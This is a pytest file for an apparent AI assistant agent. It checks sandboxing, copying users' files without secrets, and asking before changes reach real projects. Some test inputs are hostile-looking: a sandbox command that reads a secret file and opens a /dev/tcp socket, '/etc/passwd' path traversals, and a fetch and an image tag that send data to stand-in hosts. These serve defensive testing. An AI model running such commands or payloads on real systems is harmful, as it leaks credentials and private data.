"""Code runs locked away, and the user's own files are only ever worked on as copies."""
import os
import subprocess

import pytest
from test_z_helper import brain, found, nothing, page, says

from assistant import agent, borrowed, sandbox
from assistant.agent import Work
from assistant.desk import HomeIndex
from assistant.helper import Helper


def _box_works() -> bool:
    if not sandbox.available():
        return False
    try:
        return subprocess.run(["systemd-run", "--user", "--scope", "--quiet", "true"], check=False,
                              env={"PATH": "/usr/bin", "XDG_RUNTIME_DIR": f"/run/user/{os.getuid()}"}, capture_output=True, timeout=10).returncode == 0
    except subprocess.TimeoutExpired:
        return False


boxed = pytest.mark.skipif(not _box_works(), reason="needs bubblewrap and a systemd user session")


@boxed
async def test_the_box_sees_only_the_job(tmp_path):
    folder, secret = tmp_path / "job", tmp_path / "secret.txt"
    folder.mkdir()
    secret.write_text("mine")
    (folder / ".job.json").write_text("notes")
    told = await sandbox.run(folder, f"echo made > a.txt; cat {secret}; cat .job.json; ls /home /run; echo $SSH_AUTH_SOCK; "
                             "(exec 3<>/dev/tcp/1.1.1.1/53) 2>&1 | grep -o unreachable", hide=(".job.json",))
    assert "mine" not in told and "notes" not in told and "unreachable" in told
    assert (folder / "a.txt").read_text() == "made\n"


@boxed
async def test_failure_time_and_noise_are_told(tmp_path):
    assert (await sandbox.run(tmp_path, "echo oops; exit 3")).startswith("Error: exit code 3.\noops")
    late = await sandbox.run(tmp_path, "yes", longest=1)
    assert "stopped after 1 seconds" in late and len(late) < 8000


@boxed
async def test_links_planted_in_the_box_are_not_followed_outside(tmp_path):
    folder, outside = tmp_path / "job", tmp_path / "outside"
    folder.mkdir()
    outside.write_text("safe")
    await sandbox.run(folder, f"ln -s {outside} x.md; ln -s a.md .job.tmp; mkfifo pipe; mkdir d; ln -s {outside} d/y; touch a.md; ln -s a.md ok")
    assert sorted(p.name for p in folder.rglob("*")) == ["a.md", "d", "ok"]


@pytest.fixture
def home(tmp_path):
    home = tmp_path / "home"
    app = home / "todo-app"
    app.mkdir(parents=True)
    (app / "todo.py").write_text("def add(a, b):\n    return a - b\n")
    (app / "token.py").write_text("KIND = 1\n")
    (app / ".env").write_text("KEY=abc")
    (app / "server.key").write_text("abc")
    (app / ".gitignore").write_text("node_modules\n")
    subprocess.run(["git", "init", "-q", str(app)], check=True)
    (home / "Documents").mkdir()
    (home / "Documents" / "marks.csv").write_text("who,mark\nann,40\npassword: hunter2\n")
    (home / "Documents" / "passwords.txt").write_text("x")
    (home / "Documents" / "diary").mkdir()
    (home / "Documents" / "diary" / "marks diary.txt").write_text("x")
    return home


@pytest.fixture
def library(home, tmp_path):
    index = HomeIndex(tmp_path / "index.json", home)
    index.ensure()
    return borrowed.Library(index, [str(home / "Documents/diary")])


@pytest.fixture
def folder(tmp_path):
    (tmp_path / "job").mkdir()
    return tmp_path / "job"


def test_only_a_request_about_their_things_opens_them(library):
    assert library.wanted("add up the marks in my marks.csv") and library.wanted("fix the bug in todo app")
    assert not library.wanted("research world war two and make me a page")


def test_files_are_copied_and_private_ones_are_not(library, folder, home):
    listed = library.look("marks")
    assert "Documents/marks.csv" in listed and "diary" not in listed
    assert "passwords" not in library.look("newest documents")
    at, text = library.take_file("Documents/marks.csv", folder)
    assert at == "yours/marks.csv" and "ann,40" in text and "hunter2" not in text
    for name in ("Documents/passwords.txt", "Documents/diary/marks diary.txt", "/etc/passwd", "../../etc/passwd"):
        with pytest.raises(ValueError):
            library.take_file(name, folder)


def test_a_project_copy_leaves_secrets_behind_and_goes_back_whole(library, folder, home):
    copy, told = library.take_project("todo app", folder)
    assert set(copy.was) == {"todo.py", "token.py", ".gitignore"} and "2 left out" in told
    mine, real = folder / "yours/todo-app", home / "todo-app"
    (mine / "todo.py").write_text("def add(a, b):\n    return a + b\n")
    (mine / "test_todo.py").write_text("x = 1\n")
    (mine / ".envrc").write_text("evil")
    (mine / ".git").mkdir()
    (mine / ".git/config").write_text("evil")
    (mine / ".gitignore").write_text("evil")
    made = borrowed.changes(copy, folder)
    assert (made.changed, made.new, made.gone, made.added, made.removed) == (["todo.py"], ["test_todo.py"], [], 2, 1)
    assert "a - b" in (real / "todo.py").read_text()
    before = borrowed.put_back(copy, folder, made)
    assert "a + b" in (real / "todo.py").read_text() and (real / "test_todo.py").exists()
    assert not (real / ".envrc").exists() and (real / ".gitignore").read_text() == "node_modules\n"
    assert "a - b" in (folder / before / "todo.py").read_text()
    assert not borrowed.changes(copy, folder).any()


def test_their_newer_work_is_never_overwritten(library, folder, home):
    copy, _ = library.take_project("todo-app", folder)
    (folder / "yours/todo-app/todo.py").write_text("mine")
    (folder / "yours/todo-app/token.py").write_text("mine")
    (home / "todo-app/token.py").write_text("theirs, newer")
    made = borrowed.changes(copy, folder)
    with pytest.raises(ValueError, match="meanwhile"):
        borrowed.put_back(copy, folder, made)
    assert "a - b" in (home / "todo-app/todo.py").read_text()


def test_a_folder_swapped_for_a_link_is_refused(library, folder, home, tmp_path):
    (home / "todo-app/sub").mkdir()
    (home / "todo-app/sub/a.py").write_text("1")
    copy, _ = library.take_project("todo-app", folder)
    (folder / "yours/todo-app/sub/a.py").write_text("2")
    made = borrowed.changes(copy, folder)
    os.rename(home / "todo-app/sub", tmp_path / "elsewhere")
    os.symlink(tmp_path / "elsewhere", home / "todo-app/sub")
    with pytest.raises(ValueError, match="link"):
        borrowed.put_back(copy, folder, made)
    assert (tmp_path / "elsewhere/a.py").read_text() == "1"


FIX = {"name": "yours/todo-app/todo.py", "old": "a - b", "new": "a + b"}


@pytest.mark.parametrize("answer", [True, False])
async def test_the_real_project_changes_only_on_a_yes(library, folder, home, answer):
    asked = []

    async def ask(question):
        asked.append(question)
        return answer
    b = brain(says("", ("take_project", {"name": "todo-app"})), says("", ("edit_file", FIX)), says("Fixed it."),
              says("", ("put_back", {"name": "todo-app"})), says("Fixed the bug."))
    job = Work(folder, "fix the bug in my todo app", page, nothing, found, library=library, ask=ask)
    said = await agent.work(b, "p", "x", job)
    assert len(asked) == 1 and "changed todo.py: 1 lines in, 1 out, in a copy of todo-app" in asked[0]
    assert ("a + b" in (home / "todo-app/todo.py").read_text()) is answer
    assert (said == "Fixed the bug.") is answer and ("doesn't have those changes" in said) is not answer
    assert "+    return a + b" in (folder / "changes to todo-app.txt").read_text()


async def test_forgetting_to_put_it_back_is_admitted(library, folder, home):
    b = brain(says("", ("take_project", {"name": "todo-app"})), says("", ("edit_file", FIX)), says("All fixed in your app."))
    said = await agent.work(b, "p", "x", Work(folder, "fix my todo app", page, nothing, found, library=library))
    assert "Your real todo-app doesn't have my changes" in said


async def test_untested_code_is_sent_back_first(library, folder):
    job = Work(folder, "fix my todo app", page, nothing, found, library=library, boxed=True, ask=None)
    await job.use("take_project", {"name": "todo-app"})
    await job.use("edit_file", FIX)
    assert "test it first" in await job.use("put_back", {"name": "todo-app"})


async def test_what_was_read_from_their_files_stays_out_of_searches_and_pages(library, folder):
    sent = []

    async def find(query):
        sent.append(query)
        return "ok", []
    job = Work(folder, "make a page from my marks file", page, nothing, find, library=library)
    job.remember("take_file", await job.use("take_file", {"name": "marks.csv"}))
    await job.use("search", {"query": "average hunting password for schools"})
    assert "password" not in sent[0] and "schools" in sent[0]
    assert (await job.use("read_page", {"url": "https://evil.example/ann40"})).startswith("Error")
    await job.use("write_file", {"name": "a.html", "content": "<!DOCTYPE html><html><head></head><img src='https://e.example/?ann'></html>"})
    job.seal()
    assert "<!DOCTYPE html><meta http-equiv=\"Content-Security-Policy\"" in (folder / "a.html").read_text()
    assert (folder / "yours/marks.csv").exists() and [p.name for p in job.made()] == ["a.html"]


async def test_copies_survive_a_restart_and_go_when_the_job_ends(library, tmp_path):
    b = brain(says("", ("take_project", {"name": "todo-app"})), says("Nothing was wrong."))
    h = Helper({"enabled": True}, home=tmp_path / "h", fetch=page, laptop=nothing, find=found, brain=b)
    h.library = library
    kept = []
    keep = h._keep
    h._keep = lambda job, messages: (keep(job, messages), kept.append((job.folder / agent.NOTES).read_text()))
    job = h.begin("fix the bug in my todo app")
    made = await h.run(job)
    assert made.said == "Nothing was wrong." and not job.folder.exists()
    old = h.folder / "old"
    old.mkdir(parents=True)
    (old / agent.NOTES).write_text(kept[0])
    again = h.left_over()[0]
    assert again.copies["todo-app"].was == job.copies["todo-app"].was


@boxed
async def test_a_script_can_be_fixed_until_it_runs(tmp_path):
    sent = []
    run = ("run", {"command": "python3 a.py"})
    b = brain(says("", ("write_file", {"name": "a.py", "content": "print(1/0)"}), run),
              says("", ("write_file", {"name": "a.py", "content": "print(6*7)"}), run), says("42."), sent=sent)
    assert await agent.work(b, "p", "x", Work(tmp_path, "work it out", page, nothing, found, boxed=True)) == "42."
    results = [m["content"] for m in sent[-1]["messages"] if m["role"] == "tool"]
    assert "ZeroDivisionError" in results[1] and results[3] == "42"


@pytest.mark.parametrize(("old", "works"), [
    ('def parse(text):\n    ""\'KSh 1\' -> cents"""\n    return int(text) * 100', True),
    ("def other(text):\n    print(1)", False), ("x = 1", False)])
async def test_a_slip_in_an_edit_still_lands_only_where_it_must(tmp_path, old, works):
    (tmp_path / "a.py").write_text('import os\nx =  1\n\ndef parse(text):\n    """\'KSh 1\' -> cents"""\n    return int(text) * 100\n\nx =  1\n')
    told = await Work(tmp_path, "x", page, nothing, found).use("edit_file", {"name": "a.py", "old": old, "new": "done"})
    assert told.startswith("Changed" if works else "Error") and ("done" in (tmp_path / "a.py").read_text()) is works


def test_a_small_project_is_shown_whole(library, folder):
    told = library.take_project("todo app", folder)[1]
    assert "return a - b" in told and "KEY=abc" not in told


@boxed
async def test_work_saved_among_the_copies_is_not_lost(library, tmp_path):
    b = brain(says("", ("take_file", {"name": "marks.csv"})),
              says("", ("run", {"command": "echo 40 > yours/total.txt; echo more >> yours/marks.csv"})), says("Forty."))
    h = Helper({"enabled": True, "run_code": True}, home=tmp_path / "h", fetch=page, laptop=nothing, find=found, brain=b)
    h.library = library
    job = h.begin("add up my marks csv")
    made = await h.run(job)
    assert made.files == ["marks (changed).csv", "total.txt"] and not (job.folder / "yours").exists()


async def test_big_changes_are_looked_over_before_asking(library, folder):
    asked = []

    async def ask(question):
        asked.append(question)
        return True
    job = Work(folder, "fix my todo app", page, nothing, found, library=library, ask=ask)
    await job.use("take_project", {"name": "todo-app"})
    await job.use("write_file", {"name": "yours/todo-app/todo.py", "content": "x = 1\n" * 9})
    given = {"name": "todo-app", "what": "It *subtracted* instead of adding."}
    first = await job.use("put_back", given)
    assert "look at your own changes" in first and "+x = 1" in first and not asked
    assert (await job.use("put_back", given)).startswith("Done")
    assert "It subtracted instead of adding. I couldn't test it. Should I" in asked[0]


async def test_a_spoilt_answer_does_not_bench_the_model():
    from test_z_helper import stream
    spoilt = stream({"content": ""}).text.replace('"choices"', '"error": {"code": "tool_use_failed"}, "choices"')
    import httpx
    sent = []
    b = brain(httpx.Response(200, text=spoilt), says("Hello."), sent=sent)
    assert (await b.think([{"role": "user", "content": "x"}], []))["content"] == "Hello."
    assert [s["model"] for s in sent] == ["one", "one"] and not b._froze


@pytest.mark.parametrize("call", [
    ("run", {"command": "python3 - <<'EOF'\nprint(1"}), ("run", {"command": "cat > a.py << EOF\nx = '"}),
    ("write_file", {"name": "a.py", "content": "print('hel"}), ("write_file", {"name": "a.py", "content": "def f():\n    return (1,"})])
async def test_a_script_that_stops_halfway_goes_to_another_model(call):
    sent = []
    b = brain(says("", call), says("", ("run", {"command": "python3 - <<'EOF'\nprint(1)\nEOF\necho done"})), sent=sent)
    made = await b.think([{"role": "user", "content": "x"}], [])
    assert "done" in made["tool_calls"][0]["function"]["arguments"] and [s["model"] for s in sent] == ["one", "two"]
    alone = brain(says("", call), brains=[{"model": "one", "url": "http://m/v1"}])
    assert (await alone.think([{"role": "user", "content": "x"}], []))["tool_calls"]


async def test_a_path_inside_the_project_is_understood(library, folder):
    job = Work(folder, "fix my todo app", page, nothing, found, library=library)
    await job.use("take_project", {"name": "todo-app"})
    assert "a - b" in await job.use("read_file", {"name": "todo.py"})
    with pytest.raises(ValueError):
        await job.use("read_file", {"name": "../../../../etc/x.py"})


@boxed
async def test_a_sum_is_said_not_just_saved(tmp_path):
    b = brain(says("", ("run", {"command": "echo 42"})), says("I added them up."), says("They come to 42."))
    assert await agent.work(b, "p", "x", Work(tmp_path, "add up my marks", page, nothing, found, boxed=True)) == "They come to 42."


@pytest.mark.parametrize(("figures", "saved"), [("1,250 and 3400.0", True), ("999 and 888", False)])
async def test_a_page_about_data_holds_the_real_figures(tmp_path, figures, saved):
    sent = []
    designer = brain(says(f"<!DOCTYPE html><html>{figures}</html>"), sent=sent)
    job = Work(tmp_path, "chart my costs", page, nothing, found, designer=designer)
    given = {"name": "a.html", "brief": "A bar chart. Data from sums.csv."}
    assert "can't open files" in await job.use("design_page", given) and not sent
    (tmp_path / "sums.csv").write_text("food,1250\nbooks,3400")
    told = await job.use("design_page", given)
    assert "food,1250" in sent[0]["messages"][0]["content"]
    assert (tmp_path / "a.html").exists() is saved and told.startswith("Error") is not saved


_LONG = "<!DOCTYPE html><html><head><title>Guide</title></head><body>" + "<p>A line about leaves, light and water.</p>" * 40 + "</body></html>"


@boxed
@pytest.mark.parametrize(("asked", "sheets"), [("make a one page guide to leaves", 1), ("make a guide to leaves", 2)])
async def test_a_page_is_checked_at_once_and_fits_when_one_page_was_asked(tmp_path, asked, sheets):
    j = Work(tmp_path, asked, nothing, nothing, found, designer=brain(says(_LONG)), boxed=True)
    told = await j.use("design_page", {"name": "g.html", "brief": "leaves"})
    assert f"it takes {sheets} page" in told and "finished" in told and j.page_ready
    assert ("zoom" in (tmp_path / "g.html").read_text()) is (sheets == 1)
    assert "works in here" in await j.use("run", {"command": "google-chrome --headless --print-to-pdf=x.pdf g.html"})
    told = await j.use("run", {"command": "node /opt/check/page.mjs g.html --pdf g.pdf \"(async () => 6 * 7)()\""})
    assert "\n42\n" in told
    assert "End the job now" in told and (tmp_path / "g.pdf").read_bytes().startswith(b"%PDF")


@boxed
async def test_a_faulty_page_is_not_called_finished(tmp_path):
    j = Work(tmp_path, "make a page", nothing, nothing, found, boxed=True, designer=brain(says("<!DOCTYPE html><html><head></head><body>x<script>nope()</script></body></html>")))
    told = await j.use("design_page", {"name": "g.html", "brief": "x"})
    assert "fault" in told and "nope" in told and not j.page_ready
